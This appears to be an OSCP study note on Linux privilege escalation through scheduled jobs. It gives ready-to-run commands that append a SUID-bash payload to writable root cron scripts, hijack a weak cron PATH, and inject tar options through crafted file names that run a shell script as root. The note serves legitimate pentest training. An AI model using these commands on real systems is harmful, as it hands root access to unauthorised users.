---
title: Cron, timers, and wildcard abuse
description: Escalate through scheduled jobs — writable cron scripts, PATH-relative
  cron commands, systemd timers, and tar/rsync wildcard injection.
tags:
  - oscp
  - techniques
  - linux
  - privilege-escalation
  - cron
  - systemd
---

# Cron, timers, and wildcard abuse

[[OSCP/04-Linux-Escalation/README|Phase guide]] · [[OSCP/04-Linux-Escalation/Linux-Privilege-Escalation|Privesc overview]] · watch triggers with `pspy` from [[OSCP/04-Linux-Escalation/Linux-Enumeration|enumeration]]

A job that runs as root on a schedule is a reliable escalation if you can influence what it executes. Unlike kernel exploits, it simply waits for the next run.

## Find scheduled jobs

```bash
cat /etc/crontab; ls -la /etc/cron.*                 # system cron
crontab -l; ls -la /var/spool/cron/                  # per-user cron
systemctl list-timers --all                          # systemd timers
./pspy64                                              # observe jobs firing in real time (no root needed)
```

Record the **run-as account** and the **trigger** — a root-owned timer may still run a service as a non-root user.

## Writable cron script

If a root cron job runs a script you can write, append a payload:

```bash
ls -la /path/to/cron_script.sh                       # is it writable by you?
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /path/to/cron_script.sh
# wait for the run, then:
/tmp/rootbash -p                                      # root shell
```

## PATH-relative cron command

If a root crontab sets a weak `PATH` (e.g. `/home/user:/usr/bin`) and calls a command by name, drop a malicious binary earlier in that PATH:

```bash
# crontab shows: PATH=/home/user:... and a line calling "overwrite.sh" with no absolute path
echo -e '#!/bin/bash\ncp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > /home/user/overwrite.sh
chmod +x /home/user/overwrite.sh
```

## tar / rsync wildcard injection

A root cron job that runs `tar * ` / `rsync` in a writable directory treats attacker-named files as options:

```bash
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > shell.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'      # tar runs shell.sh as root on its next run
```

## Prove it

Capture the job, its run-as identity, the writable dependency, and the resulting root proof. Note timing (when the job fires) and clean up the files/edits you planted.
